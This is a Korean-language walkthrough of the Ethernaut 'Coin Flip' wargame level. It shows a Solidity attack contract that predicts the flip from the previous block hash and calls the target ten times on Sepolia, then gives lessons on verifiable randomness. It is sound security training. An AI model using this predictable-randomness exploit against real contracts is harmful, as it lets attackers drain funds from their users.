# Level 3: Coin Flip

## 목표
- 동전 던지기 결과를 10번 연속으로 맞히기

## 풀이 과정
1. `contract.abi.map(x => [x.name, x.type, x.stateMutability])`로 확인하니 constructor를 빼면 `consecutiveWins`(view)와 `flip`(nonpayable) 두 개였다. payable 함수가 없으므로 공격 지점은 `flip` 하나다.

2. 코드를 보니 동전 결과는 직전 블록의 해시를 `FACTOR`(2²⁵⁵)로 나눈 값으로 정해졌다. 결과는 0 아니면 1이고, 내 추측과 같으면 `consecutiveWins`가 1 늘고 다르면 0으로 초기화된다.
   블록 해시는 블록체인에 공개된 값이라 누구나 볼 수 있다. 랜덤처럼 보이지만 결과를 미리 계산할 수 있다.

3. 콘솔에서 해시를 보고 계산한 뒤 `flip`을 보내면, 그사이 새 블록이 만들어져 내 거래가 다른 블록에 들어갈 수 있다. 그래서 계산과 `flip` 호출을 한 거래 안에서 하는 공격 컨트랙트를 만들었다.
   같은 거래는 같은 블록에서 실행되므로, 공격 컨트랙트가 본 `block.number - 1`의 해시와 CoinFlip이 본 해시가 같다. 따라서 항상 정답을 맞힌다.
   ```solidity
   // SPDX-License-Identifier: MIT
   pragma solidity ^0.8.0;

   interface ICoinFlip {
       function flip(bool _guess) external returns (bool);
   }

   contract CoinFlipAttack {
       ICoinFlip public target;
       uint256 constant FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968; // 2^255, 나누면 결과가 0 또는 1

       constructor(address _target) {
           target = ICoinFlip(_target); // 공격할 CoinFlip 인스턴스 주소
       }

       function attack() external {
           uint256 blockValue = uint256(blockhash(block.number - 1)); // 직전 블록의 해시를 숫자로 바꾼 값
           uint256 coinFlip = blockValue / FACTOR;
           bool side = coinFlip == 1 ? true : false; // CoinFlip과 같은 계산: 1이면 true, 0이면 false
           target.flip(side);
       }
   }
   ```

4. 실행
   - Remix에서 컴파일하고, Environment를 Browser Extension(MetaMask)으로 바꿔 Sepolia에 배포했다. constructor의 `_target`에는 콘솔에서 `contract.address`로 확인한 인스턴스 주소를 넣었다.
   - `target`을 Call해서 인스턴스 주소와 같은지 확인한 뒤 `attack`을 한 번 실행했다.
   ```js
   (await contract.consecutiveWins()).toString()   // 1 확인
   ```
   거래가 완료될 때마다 `attack`을 다시 실행해서 10을 채우고 제출했다.

## 삽질한 것
- Remix의 Environment를 Monad VM으로 둔 채 배포하려고 했다. Remix VM, Monad VM은 브라우저 안에서만 도는 가짜 체인이라 Sepolia의 인스턴스에 닿지 않는다. Browser Extension으로 바꿔서 해결했다.
- 처음에는 틀려도 기록이 그대로 남는다고 착각해서, 찍어서 20번쯤 하면 될 거라고 생각했다. 실제로는 틀리면 0으로 초기화되므로 찍어서 10연속을 만들려면 평균 약 2,046번이 필요하다.
- 반복문으로 `flip`을 10번 한 번에 부르려고 했다. 반복문은 한 거래 안에서 돌아서 모든 호출이 같은 블록에서 실행된다. 두 번째 호출에서 `lastHash == blockValue` 검사에 걸려 revert되고, revert는 거래 전체를 되돌리므로 첫 번째로 맞힌 점수까지 취소된다.

## 배운 것
- 블록 해시처럼 공개된 값으로 만든 랜덤은 예측할 수 있다. 제대로 하려면 Chainlink VRF처럼 검증 가능한 외부 난수를 써야 한다.
- 같은 거래 안에서 일어나는 일은 같은 블록에서 실행된다. 그래서 공격 컨트랙트와 대상 컨트랙트가 같은 블록 정보를 본다.
- `lastHash` 검사는 한 블록에서 여러 번 호출하는 것은 막지만, 블록마다 한 번씩 정확히 맞히는 공격은 막지 못한다.
- 추측이 틀리는 것과 revert는 다르다. 틀리면 `flip`이 끝까지 실행되고 코드가 0을 저장한다. revert되면 거래 전체가 없던 일이 되어 이전 점수가 그대로 남는다.
